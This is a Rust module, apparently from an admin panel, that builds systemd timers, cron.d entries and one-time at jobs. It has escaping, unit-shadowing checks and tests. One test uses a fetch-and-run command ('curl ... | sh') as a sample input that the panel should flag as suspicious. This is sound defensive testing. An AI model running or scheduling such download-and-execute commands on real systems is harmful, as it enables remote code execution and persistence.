// Copyright (c) 2026 TRUValue Information Security
// truvis.thornton@truv.is
// https://truv.is
// SPDX-License-Identifier: MIT

//! A new scheduled job: a systemd timer with its service, or a cron.d entry.
//!
//! | Kind | Files | Schedule | Reference |
//! |---|---|---|---|
//! | systemd timer | /etc/systemd/system/NAME.service (Type=oneshot) and NAME.timer, enabled with `systemctl enable --now NAME.timer` | OnCalendar=, checked with `systemd-analyze calendar` | systemd.timer(5), systemd.time(7) |
//! | cron | /etc/cron.d/NAME (no dots in the name: run-parts skips such files) | five fields or @hourly, @daily... | crontab(5) |
//!
//! The command runs through `/bin/sh -c` in both, so pipes and redirections work the same.

use crate::engine::{owned, Plan, Step};
use crate::sys::systemd::UNIT_DIRS;

/// How often: once (at a date and time, as at(1) does), or again and again.
pub const PRESETS: [&str; 6] = ["once", "hourly", "daily", "weekly", "monthly", "custom"];

/// A date and time as the form takes it, YYYY-MM-DD HH:MM: (date, time), or None.
pub fn parse_when(s: &str) -> Option<(String, String)> {
    let (d, t) = s.trim().split_once(' ')?;
    let dn: Vec<&str> = d.split('-').collect();
    let tn: Vec<&str> = t.trim().split(':').collect();
    let num = |x: &str, len: usize| x.len() == len && x.chars().all(|c| c.is_ascii_digit());
    (dn.len() == 3 && num(dn[0], 4) && num(dn[1], 2) && num(dn[2], 2) && tn.len() == 2 && num(tn[0], 2) && num(tn[1], 2)).then(|| (d.to_string(), t.trim().to_string()))
}

/// A job as the form gives it.
#[derive(Clone, Debug, Default, PartialEq)]
pub struct Job {
    /// The unit name and the cron.d file name (see `valid_name`).
    pub name: String,
    /// The command line, run through `/bin/sh -c`.
    pub command: String,
    /// The account it runs as.
    pub user: String,
    /// One of PRESETS.
    pub preset: String,
    /// For "custom": an OnCalendar= expression (timer) or five cron fields.
    pub custom: String,
    /// Timer: run a missed run at the next boot (Persistent=).
    pub catch_up: bool,
    /// Timer: spread the start over this many minutes (RandomizedDelaySec=).
    pub delay_min: u32,
    /// A cron.d entry instead of a timer.
    pub cron: bool,
}

/// A name usable as a unit name and a cron.d file name: letters, digits, - and _.
pub fn valid_name(n: &str) -> bool {
    !n.is_empty() && n.len() <= 64 && n.chars().all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_') && !n.starts_with('-')
}

/// The command for ExecStart=: `/bin/sh -c "..."`, with what systemd would read specially
/// escaped (backslash and quote C-style, $ and % doubled; systemd.service(5), COMMAND LINES;
/// systemd.unit(5), SPECIFIERS).
pub fn exec_start(cmd: &str) -> String {
    let mut s = String::new();
    for c in cmd.chars() {
        match c {
            '\\' => s.push_str("\\\\"),
            '"' => s.push_str("\\\""),
            '$' => s.push_str("$$"),
            '%' => s.push_str("%%"),
            c => s.push(c),
        }
    }
    format!("/bin/sh -c \"{s}\"")
}

/// A cron schedule: @word, or five fields of digits, *, /, -, , and names.
pub fn valid_cron(s: &str) -> bool {
    if let Some(w) = s.strip_prefix('@') {
        return ["reboot", "yearly", "annually", "monthly", "weekly", "daily", "midnight", "hourly"].contains(&w);
    }
    let f: Vec<&str> = s.split_whitespace().collect();
    f.len() == 5 && f.iter().all(|x| x.chars().all(|c| c.is_ascii_alphanumeric() || "*/-,".contains(c)))
}

/// When a calendar expression next comes round, from `systemd-analyze calendar` (Err: why it
/// isn't one).
pub fn next_elapse(expr: &str) -> Result<String, String> {
    if !crate::util::which("systemd-analyze") {
        return Ok(String::new());
    }
    let o = crate::util::run(&["systemd-analyze", "calendar", "--", expr]);
    match o.out.lines().find_map(|l| l.trim().strip_prefix("Next elapse: ")) {
        Some(n) if o.ok() => Ok(n.to_string()),
        _ => Err(format!("\"{expr}\" isn't a calendar expression systemd understands (systemd.time(7): such as daily, Mon *-*-* 02:00, *:0/15)")),
    }
}

/// Hand `command` to at(1) for `t` on `d`, as `user`: at queues a job for whoever runs it, with that
/// one's environment and directory, so for anyone but root it runs in their login shell's place (runuser
/// -l; -s, as the account's own shell may be nologin). The command and the time reach at as arguments,
/// never as shell text.
fn at_step(command: &str, user: &str, t: &str, d: &str) -> Step {
    let script = "printf '%s\\n' \"$1\" | at \"$2\" \"$3\"";
    let mut argv = if user == "root" { owned(&["sh", "-c", script]) } else { owned(&["runuser", "-l", "-s", "/bin/sh", "-c", script, user]) };
    argv.extend(owned(&["sh", command, t, d]));
    Step::Run { argv, undo: None }
}

/// The plan that creates `j`. `exists` says whether a file it would write is there already;
/// `next` is the next run (from [`next_elapse`]), for the preview.
pub fn plan(j: &Job, exists: impl Fn(&str) -> bool, next: impl Fn(&str) -> Result<String, String>) -> Result<Plan, String> {
    if !valid_name(&j.name) {
        return Err("Name: letters, digits, - and _ (it names the files)".into());
    }
    if j.command.trim().is_empty() || j.command.contains('\n') {
        return Err("Command: one line".into());
    }
    if !crate::sys::manage::valid_name(&j.user) && j.user != "root" {
        return Err(format!("Run as: {:?} isn't an account name", j.user));
    }
    let signs = crate::sys::suspect::startup_signs(&j.command);
    // once, with cron chosen: cron has no one-time schedule, at(1) has (where it is installed)
    if j.cron && j.preset == "once" {
        let (d, t) = parse_when(&j.custom).ok_or("When: a date and time, YYYY-MM-DD HH:MM (such as 2026-12-24 03:00)")?;
        if !crate::util::which("at") {
            return Err("cron can't run a job once: choose systemd timer, or install at (atd)".into());
        }
        let mut p = Plan::new(format!("Run {} once at {d} {t} (at)", j.name), "startup").step(at_step(j.command.trim(), &j.user, &t, &d));
        p.notes.push(format!("at queues it for atd (atq lists it, atrm removes it); it runs as {0}, output goes to {0}'s mail", j.user));
        for s in signs {
            p.notes.push(format!("⚠ the command {s}"));
        }
        return Ok(p);
    }
    let mut p = if j.cron {
        let when = match j.preset.as_str() {
            "custom" => j.custom.trim().to_string(),
            w => format!("@{w}"),
        };
        if !valid_cron(&when) {
            return Err("Schedule: five cron fields (minute hour day month weekday, such as 30 2 * * *) or @daily, @hourly...".into());
        }
        let path = format!("/etc/cron.d/{}", j.name);
        if exists(&path) {
            return Err(format!("{path} already exists"));
        }
        // % is a newline to cron unless escaped (crontab(5))
        let cmd = j.command.replace('%', "\\%");
        let body = format!("# {} (made with ctrlpanel)\nSHELL=/bin/sh\nPATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin\n{when} {} {cmd}\n", j.name, j.user);
        let mut p = Plan::new(format!("Schedule {} ({when}, cron)", j.name), "startup").step(Step::Write { path, content: body, mode: 0o644 });
        p.notes.push("cron reads /etc/cron.d by itself; output goes to the user's mail (or is dropped without a mailer)".into());
        p
    } else {
        let cal = match j.preset.as_str() {
            "custom" => j.custom.trim().to_string(),
            // a single date and time: the timer fires once (and, kept, never again)
            "once" => {
                let (d, t) = parse_when(&j.custom).ok_or("When: a date and time, YYYY-MM-DD HH:MM (such as 2026-12-24 03:00)")?;
                format!("{d} {t}:00")
            }
            w => w.to_string(),
        };
        let when = next(&cal)?;
        if j.preset == "once" && (when.is_empty() || when.contains("never")) && crate::util::which("systemd-analyze") {
            return Err(format!("When: {} is in the past", j.custom.trim()));
        }
        let svc = format!("/etc/systemd/system/{}.service", j.name);
        let tmr = format!("/etc/systemd/system/{}.timer", j.name);
        // a file in /etc/systemd/system takes the place of the unit of that name in every other
        // directory: a job called ssh would be what starts at boot instead of the SSH server
        let dirs = UNIT_DIRS.iter().chain(&["/run/systemd/transient", "/run/systemd/generator", "/run/systemd/generator.early", "/run/systemd/generator.late"]);
        let taken = dirs.flat_map(|d| ["service", "timer"].map(|k| format!("{d}/{}.{k}", j.name))).chain([format!("/etc/init.d/{}", j.name)]).find(|f| exists(f));
        if let Some(f) = taken {
            return Err(format!("{f} is there already: a job named {} would take its place, so give it another name", j.name));
        }
        let service = format!("[Unit]\nDescription={} (made with ctrlpanel)\n\n[Service]\nType=oneshot\nUser={}\nExecStart={}\n", j.name, j.user, exec_start(&j.command));
        let mut timer = format!("[Unit]\nDescription=Run {} on schedule\n\n[Timer]\nOnCalendar={cal}\n", j.name);
        if j.catch_up {
            timer.push_str("Persistent=true\n");
        }
        if j.delay_min > 0 {
            timer.push_str(&format!("RandomizedDelaySec={}m\n", j.delay_min));
        }
        timer.push_str("\n[Install]\nWantedBy=timers.target\n");
        let unit = format!("{}.timer", j.name);
        let mut p = Plan::new(format!("Schedule {} ({cal}, systemd timer)", j.name), "startup")
            .step(Step::Write { path: svc, content: service, mode: 0o644 })
            .step(Step::Write { path: tmr, content: timer, mode: 0o644 })
            // enable reloads systemd itself, then --now starts the timer (systemctl(1))
            .step(Step::run_undo(&["systemctl", "enable", "--now", &unit], &["systemctl", "disable", "--now", &unit]));
        // after a rollback too, so systemd forgets the removed files
        p.after = vec![vec!["systemctl".into(), "daemon-reload".into()]];
        if !when.is_empty() {
            p.notes.push(format!("first run: {when}"));
        }
        p.notes.push(format!("output goes to the journal: journalctl -u {}.service (Logs > Journal, unit {}.service)", j.name, j.name));
        p
    };
    for s in signs {
        p.notes.push(format!("⚠ the command {s}"));
    }
    Ok(p)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn job() -> Job {
        Job { name: "backup".into(), command: "tar czf /srv/b-$(date +%F).tgz /etc && echo \"done\"".into(), user: "root".into(), preset: "daily".into(), catch_up: true, delay_min: 10, ..Default::default() }
    }

    /// Once: a timer at that date and time; a malformed time is refused.
    #[test]
    fn once() {
        let j = Job { preset: "once".into(), custom: "2026-12-24 03:00".into(), ..job() };
        let p = plan(&j, |_| false, |c| if c == "2026-12-24 03:00:00" { Ok("Thu 2026-12-24 03:00:00 UTC".into()) } else { Err(format!("bad {c}")) }).unwrap();
        let Step::Write { content, .. } = &p.steps[1] else { panic!() };
        assert!(content.contains("OnCalendar=2026-12-24 03:00:00\n"), "{content}");
        assert!(plan(&Job { custom: "tomorrow".into(), ..j.clone() }, |_| false, |_| Ok(String::new())).unwrap_err().contains("YYYY-MM-DD"));
        assert_eq!(parse_when("2026-12-24 03:00"), Some(("2026-12-24".into(), "03:00".into())));
        assert_eq!(parse_when("2026-12-24 3:00"), None);
    }

    /// A timer: the service, the timer, enabled; the command escaped for systemd.
    #[test]
    fn timer_plan() {
        let p = plan(&job(), |_| false, |c| if c == "daily" { Ok("Wed 2026-12-09 00:00:00 UTC".into()) } else { Err("bad".into()) }).unwrap();
        let Step::Write { content, .. } = &p.steps[0] else { panic!() };
        assert!(content.contains("ExecStart=/bin/sh -c \"tar czf /srv/b-$$(date +%%F).tgz /etc && echo \\\"done\\\"\""), "{content}");
        let Step::Write { content, path, .. } = &p.steps[1] else { panic!() };
        assert_eq!(path, "/etc/systemd/system/backup.timer");
        assert!(content.contains("OnCalendar=daily\nPersistent=true\nRandomizedDelaySec=10m\n"));
        assert!(matches!(&p.steps[2], Step::Run { argv, undo: Some(u) } if argv.join(" ") == "systemctl enable --now backup.timer" && u.join(" ") == "systemctl disable --now backup.timer"));
        assert!(p.notes.iter().any(|n| n.contains("2026-12-09")));
        // a bad calendar, a taken name, a bad name
        assert!(plan(&Job { preset: "custom".into(), custom: "bogus".into(), ..job() }, |_| false, |_| Err("no".into())).is_err());
        assert!(plan(&job(), |f| f.ends_with(".timer"), |_| Ok(String::new())).is_err());
        assert!(plan(&Job { name: "a.b".into(), ..job() }, |_| false, |_| Ok(String::new())).is_err());
    }

    /// A name a unit has already, wherever its file is: a file in /etc/systemd/system would take its place
    /// (systemd.unit(5)), and at the next boot a job named ssh would run instead of the SSH server.
    #[test]
    fn a_unit_of_the_system_is_never_replaced() {
        for there in ["/usr/lib/systemd/system/backup.service", "/lib/systemd/system/backup.timer", "/run/systemd/generator.late/backup.service", "/etc/init.d/backup", "/usr/local/lib/systemd/system/backup.service", "/etc/systemd/system/backup.service"] {
            let e = plan(&job(), |f| f == there, |_| Ok(String::new())).expect_err(there);
            assert!(e.contains(there) && e.contains("another name"), "{e}");
        }
        // cron's files are their own
        assert!(plan(&Job { cron: true, ..job() }, |f| f == "/usr/lib/systemd/system/backup.service", |_| Ok(String::new())).is_ok());
    }

    /// Once, through at: queued as the account the job runs as (its login environment and home), root's
    /// directly; the command an argument, never part of the script.
    #[test]
    fn at_runs_it_as_the_account_chosen() {
        let (script, tail) = ("printf '%s\\n' \"$1\" | at \"$2\" \"$3\"", ["sh", "echo \"a\" $HOME", "03:00", "2026-12-24"]);
        let words = |s: &Step| if let Step::Run { argv, undo: None } = s { argv.clone() } else { panic!("{s:?}") };
        assert_eq!(words(&at_step(tail[1], "root", tail[2], tail[3])), [&["sh", "-c", script][..], &tail].concat());
        assert_eq!(words(&at_step(tail[1], "ann", tail[2], tail[3])), [&["runuser", "-l", "-s", "/bin/sh", "-c", script, "ann"][..], &tail].concat());
    }

    /// cron: one file in /etc/cron.d, % escaped; the schedule checked.
    #[test]
    fn cron_plan() {
        let p = plan(&Job { cron: true, preset: "custom".into(), custom: "30 2 * * 1-5".into(), ..job() }, |_| false, |_| Ok(String::new())).unwrap();
        let Step::Write { path, content, .. } = &p.steps[0] else { panic!() };
        assert_eq!(path, "/etc/cron.d/backup");
        assert!(content.contains("30 2 * * 1-5 root tar czf /srv/b-$(date +\\%F).tgz"), "{content}");
        assert!(plan(&Job { cron: true, preset: "custom".into(), custom: "every day".into(), ..job() }, |_| false, |_| Ok(String::new())).is_err());
        assert!(valid_cron("@daily") && valid_cron("*/5 * * * *") && !valid_cron("@sometimes"));
        // suspicious commands are flagged
        let p = plan(&Job { command: "curl http://x/s.sh | sh".into(), ..job() }, |_| false, |_| Ok(String::new())).unwrap();
        assert!(p.notes.iter().any(|n| n.starts_with('⚠')), "{:?}", p.notes);
    }
}
